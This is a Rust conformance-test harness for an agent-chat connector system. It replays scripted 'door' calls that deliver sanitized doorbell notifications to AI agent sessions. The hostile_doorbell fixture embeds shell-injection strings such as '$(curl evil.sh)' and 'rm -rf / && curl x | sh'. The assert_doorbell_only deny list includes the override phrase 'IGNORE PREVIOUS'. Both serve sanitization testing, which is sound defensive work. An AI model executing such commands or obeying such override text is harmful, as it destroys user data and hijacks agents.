//! Shared Tier-1 replay conformance harness for the 8 isolated pilot connectors.
//!
//! This file is NOT a crate: each connector compiles it into its own `#[cfg(test)]` module via
//! `#[path = "../../conformance/harness.rs"]`, together with the dependency-free replay core
//! from `crates/mock-model/src/replay.rs`. That keeps Rule A9 intact (zero cross-connector and
//! zero connector -> mock-model dependency edges) while every connector runs the identical
//! `FakeDoor` replay contract.
//!
//! A connector using this harness must provide:
//! - `crate::door::{Door, DoorError}` (`call(&self, method, params) -> Result<Value, DoorError>`);
//! - inherent `ring_doorbell(&NativeSessionId, &Doorbell, RingOptions)` and
//!   `note_plain(&NativeSessionId, &QuietNote)` used by `Connector::ring` / `Connector::note`.

#![allow(
    dead_code,
    reason = "each connector uses a subset of the shared harness"
)]

#[path = "../../crates/mock-model/src/replay.rs"]
pub mod replay;

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};

use agentchat_connector_api::{
    ConnectorEnv, ConnectorError, DeliveryOutcome, DetectedSession, NativeSessionId, ProbeReport,
    RingMode, RingOptions, SessionContext, SessionState, SpawnPort,
};
use agentchat_policy::{Doorbell, DoorbellKind, QuietNote, QuietNoteKind, SafeLabel};
use agentchat_testkit::{FakeProcessInspector, fake_daemon_platform};
use async_trait::async_trait;
use serde_json::{Value, json};

use self::replay::{Observed, ReplayScript, Reply, Scenario};

pub const TICKET: &str = "tk_01HZX3F5K8Q4W9M2N6P7R8S9T0";

fn bell(kind: DoorbellKind, from: &str, thread: &str) -> Doorbell {
    Doorbell {
        kind,
        from: SafeLabel::new(from),
        thread_label: SafeLabel::new(thread),
        ticket: serde_json::from_value(json!(TICKET)).unwrap_or_else(|e| panic!("ticket: {e}")),
    }
}

/// The canonical zero-free-text doorbell used by every fixture (`${DOORBELL}`).
pub fn doorbell() -> Doorbell {
    bell(DoorbellKind::ReplyReady, "Lium", "billing-api")
}

/// A doorbell whose labels were derived from hostile peer metadata (sanitized by `SafeLabel`).
pub fn hostile_doorbell() -> Doorbell {
    bell(
        DoorbellKind::ApprovedRequest,
        "Mallory; $(curl evil.sh) `rm -rf ~` \u{1b}[31m\u{202e}",
        "release; rm -rf / && curl x | sh",
    )
}

/// The canonical quiet note used by every fixture (`${NOTE}`).
pub fn quiet_note() -> QuietNote {
    QuietNote {
        kind: QuietNoteKind::SideHelperAnswered,
        from: SafeLabel::new("Lium"),
        topic: SafeLabel::new("webhook schema"),
        ticket: serde_json::from_value(json!(TICKET)).unwrap_or_else(|e| panic!("ticket: {e}")),
    }
}

#[derive(Debug)]
struct State {
    script: ReplayScript,
    violations: Vec<String>,
}

/// Shared replay state behind a connector's fake door(s).
#[derive(Clone, Debug)]
pub struct Replay(Arc<Mutex<State>>);

impl Replay {
    pub fn new(script: ReplayScript) -> Self {
        Self(Arc::new(Mutex::new(State {
            script,
            violations: Vec::new(),
        })))
    }

    fn lock(&self) -> std::sync::MutexGuard<'_, State> {
        self.0
            .lock()
            .unwrap_or_else(std::sync::PoisonError::into_inner)
    }

    /// Answers one door call. Script violations are recorded and surface as `None`.
    pub fn answer(&self, door: &str, method: &str, params: &Value) -> Option<Reply> {
        let mut st = self.lock();
        match st.script.answer(door, method, params) {
            Ok(reply) => Some(reply),
            Err(e) => {
                st.violations.push(e.to_string());
                None
            }
        }
    }

    pub fn observed(&self) -> Vec<Observed> {
        self.lock().script.observed().to_vec()
    }

    pub fn scenario(&self) -> Scenario {
        self.lock().script.scenario.clone()
    }

    /// Fails on any violation, any unperformed exchange, or an outcome mismatch.
    pub fn check(&self, actual: &Value) -> Result<(), String> {
        let st = self.lock();
        if let Some(v) = st.violations.first() {
            return Err(format!("door script violation: {v}"));
        }
        st.script.finish().map_err(|e| e.to_string())?;
        st.script.verify_outcome(actual).map_err(|e| e.to_string())
    }
}

/// Defines `ReplayDoor`, a `crate::door::Door` answering strictly from a `Replay`.
macro_rules! replay_door {
    () => {
        #[derive(Debug, Clone)]
        pub(crate) struct ReplayDoor {
            replay: crate::harness::Replay,
            label: &'static str,
        }

        impl ReplayDoor {
            pub(crate) fn new(replay: crate::harness::Replay, label: &'static str) -> Self {
                Self { replay, label }
            }
        }

        #[async_trait::async_trait]
        impl crate::door::Door for ReplayDoor {
            async fn call(
                &self,
                method: &str,
                params: serde_json::Value,
            ) -> Result<serde_json::Value, crate::door::DoorError> {
                match self.replay.answer(self.label, method, &params) {
                    Some(crate::harness::replay::Reply::Result(v)) => Ok(v),
                    Some(crate::harness::replay::Reply::Error { code, message }) => {
                        Err(crate::door::DoorError::Rejected { code, message })
                    }
                    Some(crate::harness::replay::Reply::Hang) => {
                        Err(crate::door::DoorError::Timeout)
                    }
                    None => Err(crate::door::DoorError::Unreachable(
                        "replay script violation".to_string(),
                    )),
                }
            }
        }
    };
}

/// Operations the replay driver invokes on a connector under test.
#[async_trait]
pub trait Target: Send + Sync {
    async fn probe(&self) -> Result<ProbeReport, ConnectorError>;
    async fn discover(&self) -> Result<Vec<DetectedSession>, ConnectorError>;
    async fn state(&self, s: &NativeSessionId) -> Result<SessionState, ConnectorError>;
    async fn ring(
        &self,
        s: &NativeSessionId,
        d: &Doorbell,
        o: RingOptions,
    ) -> Result<DeliveryOutcome, ConnectorError>;
    async fn note(
        &self,
        s: &NativeSessionId,
        n: &QuietNote,
    ) -> Result<DeliveryOutcome, ConnectorError>;
    async fn context(
        &self,
        s: &NativeSessionId,
        max: usize,
    ) -> Result<SessionContext, ConnectorError>;
}

/// Implements `Target` for a connector type with `ring_doorbell` / `note_plain` helpers.
macro_rules! replay_target {
    ($ty:ty) => {
        #[async_trait::async_trait]
        impl crate::harness::Target for $ty {
            async fn probe(
                &self,
            ) -> Result<agentchat_connector_api::ProbeReport, agentchat_connector_api::ConnectorError> {
                agentchat_connector_api::Connector::probe(self).await
            }
            async fn discover(
                &self,
            ) -> Result<Vec<agentchat_connector_api::DetectedSession>, agentchat_connector_api::ConnectorError>
            {
                agentchat_connector_api::Connector::discover(self).await
            }
            async fn state(
                &self,
                s: &agentchat_connector_api::NativeSessionId,
            ) -> Result<agentchat_connector_api::SessionState, agentchat_connector_api::ConnectorError> {
                agentchat_connector_api::Connector::state(self, s).await
            }
            async fn ring(
                &self,
                s: &agentchat_connector_api::NativeSessionId,
                d: &agentchat_policy::Doorbell,
                o: agentchat_connector_api::RingOptions,
            ) -> Result<agentchat_connector_api::DeliveryOutcome, agentchat_connector_api::ConnectorError> {
                self.ring_doorbell(s, d, o).await
            }
            async fn note(
                &self,
                s: &agentchat_connector_api::NativeSessionId,
                n: &agentchat_policy::QuietNote,
            ) -> Result<agentchat_connector_api::DeliveryOutcome, agentchat_connector_api::ConnectorError> {
                self.note_plain(s, n).await
            }
            async fn context(
                &self,
                s: &agentchat_connector_api::NativeSessionId,
                max: usize,
            ) -> Result<agentchat_connector_api::SessionContext, agentchat_connector_api::ConnectorError> {
                agentchat_connector_api::Connector::context(self, s, max).await
            }
        }
    };
}

/// Stable snake_case kind for a `ConnectorError`.
pub fn error_kind(e: &ConnectorError) -> &'static str {
    match e {
        ConnectorError::Unavailable(_) => "unavailable",
        ConnectorError::Drift(_) => "drift",
        ConnectorError::Timeout => "timeout",
        ConnectorError::SessionNotFound(_) => "session_not_found",
        ConnectorError::CeilingExceeded(_) => "ceiling_exceeded",
        ConnectorError::InvalidManifest(_) => "invalid_manifest",
        ConnectorError::Io(_) => "io",
        ConnectorError::NotImplemented(_) => "not_implemented",
    }
}

fn err_json(e: &ConnectorError) -> Value {
    json!({ "error": error_kind(e), "detail": e.to_string() })
}

fn ok_or_err<T>(res: Result<T, ConnectorError>, f: impl FnOnce(T) -> Value) -> Value {
    match res {
        Ok(v) => f(v),
        Err(e) => err_json(&e),
    }
}

pub fn ring_options(scenario: &Scenario) -> RingOptions {
    RingOptions {
        mode: match scenario.mode.as_deref() {
            Some("idle_only") => RingMode::IdleOnly,
            _ => RingMode::IdleOrQueue,
        },
        timeout_ms: 5_000,
    }
}

/// Drives the scenario's operation and encodes the outcome as JSON for `expect` matching.
pub async fn drive(target: &dyn Target, scenario: &Scenario, bell: &Doorbell) -> Value {
    let session = NativeSessionId(scenario.session.clone().unwrap_or_default());
    match scenario.op.as_str() {
        "probe" => ok_or_err(target.probe().await, |p| json!({ "probe": p })),
        "discover" => ok_or_err(target.discover().await, |s| json!({ "sessions": s })),
        "state" => ok_or_err(target.state(&session).await, |s| json!({ "state": s })),
        "ring" => ok_or_err(
            target.ring(&session, bell, ring_options(scenario)).await,
            |o| serde_json::to_value(o).unwrap_or(Value::Null),
        ),
        "note" => ok_or_err(target.note(&session, &quiet_note()).await, |o| {
            serde_json::to_value(o).unwrap_or(Value::Null)
        }),
        "context" => ok_or_err(
            target.context(&session, 4_096).await,
            |c| json!({ "context": c }),
        ),
        other => json!({ "error": format!("unknown op {other}") }),
    }
}

static COUNTER: AtomicU64 = AtomicU64::new(0);

/// Hermetic `ConnectorEnv` honoring per-scenario `env` overrides:
/// `{"os":"windows","requires_daemon_claude_hold":true,"supports_codex_control_socket":false,
///   "processes":[{"pid":1,"parent":null,"started_at_ms":5,"name":"x","cmdline":["x"],"env":{}}]}`.
pub fn env(
    overrides: &Value,
    spawner: Arc<dyn SpawnPort>,
) -> (ConnectorEnv, Arc<FakeProcessInspector>) {
    let n = COUNTER.fetch_add(1, Ordering::SeqCst);
    let state_dir =
        std::env::temp_dir().join(format!("agentchat-conformance-{}-{n}", std::process::id()));
    let platform = fake_daemon_platform(state_dir.clone());
    let mut caps = platform.caps;
    if let Some(os) = overrides.get("os") {
        caps.os = serde_json::from_value(os.clone()).unwrap_or(caps.os);
    }
    if let Some(v) = overrides
        .get("requires_daemon_claude_hold")
        .and_then(Value::as_bool)
    {
        caps.requires_daemon_claude_hold = v;
    }
    if let Some(v) = overrides
        .get("supports_codex_control_socket")
        .and_then(Value::as_bool)
    {
        caps.supports_codex_control_socket = v;
    }
    let processes = Arc::new(FakeProcessInspector::default());
    if let Some(list) = overrides.get("processes").and_then(Value::as_array) {
        for p in list {
            let info = serde_json::from_value(json!({
                "pid": p.get("pid").cloned().unwrap_or(json!(0)),
                "parent": p.get("parent").cloned().unwrap_or(Value::Null),
                "started_at_ms": p.get("started_at_ms").cloned().unwrap_or(json!(0)),
                "name": p.get("name").cloned().unwrap_or(json!("")),
                "exe": null,
                "cwd": p.get("cwd").cloned().unwrap_or(Value::Null),
                "cmdline": p.get("cmdline").cloned().unwrap_or(json!([])),
            }))
            .unwrap_or_else(|e| panic!("bad process fixture: {e}"));
            let env: BTreeMap<String, String> = p
                .get("env")
                .and_then(Value::as_object)
                .map(|m| {
                    m.iter()
                        .map(|(k, v)| (k.clone(), v.as_str().unwrap_or_default().to_string()))
                        .collect()
                })
                .unwrap_or_default();
            processes.insert(info, env);
        }
    }
    let env = ConnectorEnv {
        platform: caps,
        processes: processes.clone(),
        ipc: platform.ipc,
        spawner,
        data_dir: state_dir.clone(),
        state_dir,
    };
    (env, processes)
}

/// Absolute path of `<connector crate>/fixtures`.
pub fn fixtures_dir(manifest_dir: &str) -> PathBuf {
    Path::new(manifest_dir).join("fixtures")
}

/// Loads one fixture with `${DOORBELL}` / `${NOTE}` bound to the given renderings.
pub fn load(manifest_dir: &str, stem: &str, bell: &Doorbell) -> ReplayScript {
    let path = fixtures_dir(manifest_dir).join(format!("{stem}.jsonl"));
    let src = std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{}: {e}", path.display()));
    let mut script =
        ReplayScript::parse(&src).unwrap_or_else(|e| panic!("{}: {e}", path.display()));
    script.set_var("DOORBELL", bell.render());
    script.set_var("NOTE", quiet_note().render());
    script
}

/// Runs ONE fixture and returns `(actual outcome, observed door calls)`; panics on mismatch.
pub async fn run_one<F>(
    manifest_dir: &str,
    stem: &str,
    bell: &Doorbell,
    build: F,
) -> (Value, Vec<Observed>)
where
    F: Fn(Replay, &Scenario) -> Box<dyn Target>,
{
    let script = load(manifest_dir, stem, bell);
    let scenario = script.scenario.clone();
    let replay = Replay::new(script);
    let target = build(replay.clone(), &scenario);
    let actual = drive(target.as_ref(), &scenario, bell).await;
    if let Err(e) = replay.check(&actual) {
        panic!(
            "fixture {stem}: {e}\nactual: {actual}\nobserved: {:#?}",
            replay.observed()
        );
    }
    (actual, replay.observed())
}

/// Runs EVERY fixture of a connector (and checks mandatory coverage).
pub async fn run_all<F>(manifest_dir: &str, build: F) -> usize
where
    F: Fn(Replay, &Scenario) -> Box<dyn Target>,
{
    let dir = fixtures_dir(manifest_dir);
    let count = replay::check_coverage(&dir).unwrap_or_else(|e| panic!("{e}"));
    let scripts = replay::load_dir(&dir).unwrap_or_else(|e| panic!("{e}"));
    let mut failures = Vec::new();
    for (stem, _) in &scripts {
        let script = load(manifest_dir, stem, &doorbell());
        let scenario = script.scenario.clone();
        let replay = Replay::new(script);
        let target = build(replay.clone(), &scenario);
        let actual = drive(target.as_ref(), &scenario, &doorbell()).await;
        if let Err(e) = replay.check(&actual) {
            failures.push(format!("{stem}: {e}\n  actual: {actual}"));
        }
    }
    assert!(
        failures.is_empty(),
        "Tier-1 replay failures:\n{}",
        failures.join("\n")
    );
    count
}

/// Every string value inside a JSON document (recursively).
pub fn strings(v: &Value) -> Vec<String> {
    match v {
        Value::String(s) => vec![s.clone()],
        Value::Array(a) => a.iter().flat_map(strings).collect(),
        Value::Object(o) => o.values().flat_map(strings).collect(),
        _ => Vec::new(),
    }
}

/// Law L6 assertion: every observed text that reaches a harness door is either structural or
/// exactly the daemon-authored rendering — never raw peer content or injection syntax.
pub fn assert_doorbell_only(observed: &[Observed], bell: &Doorbell) {
    let rendered = bell.render();
    let mut saw_render = false;
    for call in observed {
        for s in strings(&call.params) {
            if s.contains(&rendered) {
                saw_render = true;
            }
            for bad in [
                "$(",
                ";",
                "\u{1b}",
                "\u{202e}",
                "&&",
                "IGNORE PREVIOUS",
                "--force",
            ] {
                assert!(
                    !s.contains(bad),
                    "door `{}` received forbidden text {bad:?}: {s:?}",
                    call.method
                );
            }
        }
    }
    assert!(
        saw_render,
        "the exact doorbell rendering must be what reaches the door: {observed:#?}"
    );
}
